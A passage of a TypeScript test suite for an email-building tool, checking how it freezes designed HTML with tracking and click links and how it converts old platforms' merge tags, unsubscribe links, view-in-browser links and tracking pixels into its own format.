    const { frozen, links } = frozenOf(DESIGNED);
    expect(links).toEqual(["https://northwind.example/timetable", "https://northwind.example/timetable?week=1&from=email"]);
    const back = frozen.html.replace(/https:\/\/links\.northwind\.example\/e\/c\/\{\{k\}\}\/(\d)/g, (_m, n: string) => links[Number(n) - 1].replace(/&/g, "&amp;")).replace(/<img src="https:\/\/links\.northwind\.example\/e\/o\/[^>]*>/, "");
    const [before, after] = back.split(/<!--\[if mso\]><table role="presentation" [^>]*width="100%"><tr><td align="center" bgcolor="#e8eef0"/);       // (ours, on the page's own colour)
    // (what's added to its <html> and its <body>, so that nothing cuts the footer off, is in render.test.ts)
    const plain = (html: string) => html.replace(/<(html|body) [^>]*>/g, "<$1>");
    // (two closing braces side by side would be a field to Amazon, so there's a space between them)
    expect(plain(before).trim()).toBe(plain(DESIGNED).replace("display:block; } }", "display:block; } }").replace(/\s*<\/body>\s*<\/html>$/, ""));
    expect(after.endsWith("</body></html>")).toBe(true);
  });
  it("the open picture stands at the top of the body, where Gmail doesn't cut it off", () => {
    expect(frozenOf(DESIGNED).frozen.html).toMatch(/<body [^>]*><img src="https:\/\/links\.northwind\.example\/e\/o\/\{\{k\}\}\.gif"/);
    // no body, and no end to the head: after what belongs in a head
    expect(frozenOf("<html><head><style>p{color:red}</style><p>Hi</p>").frozen.html).toMatch(/<\/style>(?:<body [^>]*>)?<img src="https:\/\/links[^>]*><p>Hi/);
  });
  it("a piece of a page gets the rest of one, its style sheet up where Gmail reads it", () => {
    const { html } = frozenOf('<style>.a{color:red}</style><p class="a">Hi</p><style>.b{color:red}</style>').frozen;
    expect(html).toMatch(/^<!doctype html><html lang="en-GB"[^>]*><head>.*<style>\.a\{color:red\}<\/style><style>\.b\{color:red\}<\/style><\/head><body/);
    expect(html.match(/<style/g)).toHaveLength(2);
  });
  it("two braces together in a style sheet are parted, or Amazon would take them for a field", () => {
    expect(frozenOf("<style>@media print{a{color:red}}@media (max-width:9px){{b}}</style>Hi").frozen.html).toContain("@media print{a{color:red} }@media (max-width:9px){ {b} }");
  });
  it("an address without its https: gets one, as a mail app has no page to take it from", () => {
    expect(frozenOf('<img src="//a.example/p.png" alt=""><a href="//a.example/x">Hi</a>').frozen.html).toContain('<img src="https://a.example/p.png"');
    expect(frozenOf('<a href="//a.example/x">Hi</a>').links).toEqual(["https://a.example/x"]);
  });
});

/* ---------- what the old platform left ---------- */
describe("the old platform's tags", () => {
  const LEAVE_IT = '<a href="{{unsubscribe}}">';
  it.each([
    // somebody's name, in every way it's written
    ["Hi *|FNAME|*,", "Hi {{first_name|there}},"], ["Dear *|LNAME|*,", "Dear {{last_name}},"], ["*|EMAIL|*", "{{email}}"], ["Hello <b>*|FNAME|*</b>", "Hello <b>{{first_name|there}}</b>"],
    ["Hi {{firstName}}", "Hi {{first_name|there}}"], ["Hi {{ contact.FIRSTNAME }}", "Hi {{first_name|there}}"], ["Hi {{ subscriber.first_name }}", "Hi {{first_name|there}}"], ["Hi {{{FIRST_NAME|friend}}}", "Hi {{first_name|friend}}"],
    ["Hi {{ first_name|default:'friend' }}", "Hi {{first_name|friend}}"], ["Hi {{first_name | default: \"friend\"}}", "Hi {{first_name|friend}}"], ["Hi {{first_name | default: &quot;friend&quot;}}", "Hi {{first_name|friend}}"], ["Hi {{ person|lookup:'first_name'|default:'friend' }}", "Hi {{first_name|friend}}"],
    ['Hi {{defaultIfEmpty firstName "friend"}}', "Hi {{first_name|friend}}"], ["Hi {{capitalize firstName}}", "Hi {{first_name|there}}"], ["Hi {{ first_name | capitalize }}", "Hi {{first_name|there}}"], ["Hi {{${first_name} | default: 'friend'}}", "Hi {{first_name|friend}}"],
    ["Hi [firstname,fallback=friend]", "Hi {{first_name|friend}}"], ["Hi [[firstname]]", "Hi {{first_name|there}}"], ["Hi [First name]", "Hi {{first_name|there}}"], ["Hello [Name],", "Hello {{first_name|there}},"],
    ["Hi {$name}", "Hi {{first_name|there}}"], ["Hi {first_name}", "Hi {{first_name|there}}"], ["Hi %FIRSTNAME%", "Hi {{first_name|there}}"], ["Hi %%first_name%%", "Hi {{first_name|there}}"], ["Hi %%First Name%%", "Hi {{first_name|there}}"], ["Hi &lt;%first_name%&gt;", "Hi {{first_name|there}}"], ["Hi ${first_name}", "Hi {{first_name|there}}"],
    ['<img src="https://a.example/p.png" alt="For *|FNAME|*">', '<img src="https://a.example/p.png" alt="For {{first_name}}">'],
    // words to say instead can't be more than words
    ["Hi {{firstname|O'Brien &amp; &lt;b&gt;}}", "Hi {{first_name|O&#39;Brien &amp; &lt;b&gt;}}"],
    // its way out, wherever it is
    ['<a href="*|UNSUB|*">Stop</a>', `${LEAVE_IT}Stop</a>`], ['<a class="x" href="{{ unsubscribe_url }}" style="color:red">Stop</a>', '<a class="x" href="{{unsubscribe}}" style="color:red">Stop</a>'], ['<a href="http://*|UNSUB|*">Stop</a>', `${LEAVE_IT}Stop</a>`], ['<a href="%7B%7Bunsubscribe%7D%7D">Stop</a>', `${LEAVE_IT}Stop</a>`],
    ['<a href="{{hostedUnsubscribeUrl}}">Stop</a>', `${LEAVE_IT}Stop</a>`], ['<a href="{{{ UNSUBSCRIBE_URL }}}">Stop</a>', `${LEAVE_IT}Stop</a>`], ['<a href="%unsubscribe_url%">Stop</a>', `${LEAVE_IT}Stop</a>`], ['<a href="%%unsub_center_url%%">Stop</a>', `${LEAVE_IT}Stop</a>`], ['<a href="[[unsubscribe]]">Stop</a>', `${LEAVE_IT}Stop</a>`], ['<a href="[unsubscribe]">Stop</a>', `${LEAVE_IT}Stop</a>`], ['<a href="{$unsubscribe}">Stop</a>', `${LEAVE_IT}Stop</a>`], ['<a href="{unsubscribe}">Stop</a>', `${LEAVE_IT}Stop</a>`],
    ['<a href="*|UPDATE_PROFILE|*">Change what you get</a>', `${LEAVE_IT}Change what you get</a>`], ['<a href="{% manage_preferences_url %}">Change</a>', `${LEAVE_IT}Change</a>`], ["<unsubscribe>Stop</unsubscribe>", `${LEAVE_IT}Stop</a>`],
    // (Canva's, which breaks a link's words up)
    ['<a href="{{ update_preferences }}"><span>C</span><span>hange</span></a> or <a href="{{ unsubscribe }}">stop</a>', `${LEAVE_IT}<span>C</span><span>hange</span></a> or ${LEAVE_IT}stop</a>`], ['<a href="{{update_preferences_url}}">Change</a>', `${LEAVE_IT}Change</a>`],
    ["{% unsubscribe 'Stop these' %}", `${LEAVE_IT}Stop these</a>`], ["{{ unsubscribe_link }}", `${LEAVE_IT}Unsubscribe</a>`], ["%unsubscribe_link%", `${LEAVE_IT}Unsubscribe</a>`],
    // its company's details: ours are in the footer
    ["*|LIST:COMPANY|* *|HTML:LIST_ADDRESS_HTML|*", ""], ["{{ organization.name }}, {{ organization.full_address }}", ","], ["%%Member_Busname%% %%Member_Addr%%", ""], ["[Sender_Name] [Sender_Address]", ""], ["{accountcontactinfo}", ""],
    // "view in browser" goes, with whatever leads up to it
    ['<p>Can’t see this email? <a href="*|ARCHIVE|*">View it in your browser</a></p>', "<p></p>"], ['<td>Trouble reading this? <a href="{{ web_version_url }}">Read it online</a>.</td>', "<td></td>"], ['<webversion>View online</webversion> | <a href="https://a.example/shop">Shop</a>', '<a href="https://a.example/shop">Shop</a>'],
    ['<p><a href="{{viewInBrowserUrl}}">View in browser</a></p>', "<p></p>"], ['<p>We’ve moved. <a href="[webversion]">See it online</a></p>', "<p>We’ve moved. </p>"], ['<a href="https://a.example/1">One</a> | <a href="{{browser_url}}">Online</a> | <a href="https://a.example/2">Two</a>', '<a href="https://a.example/1">One</a> | <a href="https://a.example/2">Two</a>'],
    ['<p>Know somebody who’d like this? <a href="*|FORWARD|*">Forward it</a></p>', "<p>Know somebody who’d like this? </p>"],
    // and so does Outlook's copy of it, when it's a button
    ['Hi<!--[if mso]><v:roundrect href="{{ view_in_browser }}"><v:textbox><center>View online</center></v:textbox></v:roundrect><![endif]--><!--[if !mso]><!--><a href="{{ view_in_browser }}">View online</a><!--<![endif]-->', "Hi<!--[if mso]><![endif]--><!--[if !mso]><!--><!--<![endif]-->"],
    ['<!--[if mso]><v:rect href="{{ view_in_browser }}" fill="true"><v:textbox><![endif]-->Hi<!--[if mso]></v:textbox></v:rect><![endif]-->', '<!--[if mso]><v:rect fill="true"><v:textbox><![endif]-->Hi<!--[if mso]></v:textbox></v:rect><![endif]-->'],
    // its open counter
    ['Hi<img src="https://open.tracker.example/o.gif?u=1" width="1" height="1" alt="">', "Hi"], ['Hi<img src="https://t.example/o" style="width:1px;height:1px">', "Hi"], ['Hi<img src="https://t.example/o" style="display:none">', "Hi"], ['Hi<img src="{{ open_tracking_url }}">', "Hi"],
  ])("%s", (html, out) => {
    const got = cleanEmailHtml(html);
    expect(got.html).toBe(out);
    expect(got.removed.length).toBeGreaterThan(0);                            // it's always said
  });
  it.each(["Hi {{first_name|there}}", "{{ first_name | there }}", "{{city}} {{city|your town}}", "{{joined_on|date:long|default:\"soon\"}}", "{{food_preferences|anything}}", '<a href="{{unsubscribe}}">Stop</a>', "Tom {Jerry} [sic] 50% off, 100% yours", "[Name] of the game", "{{ sender.first_name }}", "*|LIST:RECENT|*", '<img class="phone" src="https://a.example/p.png" style="display:none" alt="">', '<img src="https://a.example/p.png" style="display:none" width="320" alt="Shown on phones by a sheet">', "Hi {{firstname|a <b>b</b>}}", '<img src="https://a.example/line.png" width="600" height="1" alt="">', "{{{{first_name}}}}"])("%s is left alone", (html) => {
    expect(cleanEmailHtml(html)).toEqual({ html, removed: [], swapped: [] });
  });
  it("which design it came from is nobody's business: neither our note of it nor what Canva puts in the head goes out", () => {
    const got = cleanEmailHtml('<!-- kanbo-from canva DAFexample01 1 2026-12-29T10:00:00Z January%20news -->\n<!DOCTYPE html><html><head><link rel="preload" as="image" href="images/a.png"><meta name="keywords" content="DAFexample01, BAFexample01"></head><body><p>Hi</p></body></html>');
    expect(got.html).not.toMatch(/kanbo|example01|preload|images|January/); expect(got.html).toContain("<p>Hi</p>"); expect(got.removed).toEqual([]);
  });
  it("our link takes its place in the email too, and a person's name can hold anything", () => {
    const { frozen } = frozenOf('<p>Hi *|FNAME|*</p><a href="*|UNSUB|*">Stop these</a>');
    expect(frozen.html).toContain(`<p>Hi {{h0}}</p><a href="${LEAVE}">Stop these</a>`);
    expect(frozen.text).toContain(`Stop these: ${LEAVE}`);
  });
  it("says what it took out in plain words, once for each kind, and what it put in place of what", () => {
    const got = cleanEmailHtml('<script>1</script><script>2</script><form><input></form>Hi *|FNAME|* <a href="*|UNSUB|*">x</a><x-card>y</x-card><img src="https://a.example/p.svg" onerror="x">');
    expect(got.removed).toEqual(["The old platform’s unsubscribe link. Ours is in its place", "The old platform’s tag for a name. Our field is in its place", "3 scripts. Mail apps never run them", "A form. Mail apps don’t send them, so link to one on a web page", "Tags mail apps don’t know: x-card"]);
    expect(got.swapped).toEqual([{ was: "*|FNAME|*", now: "{{first_name|there}}" }]);
  });
});
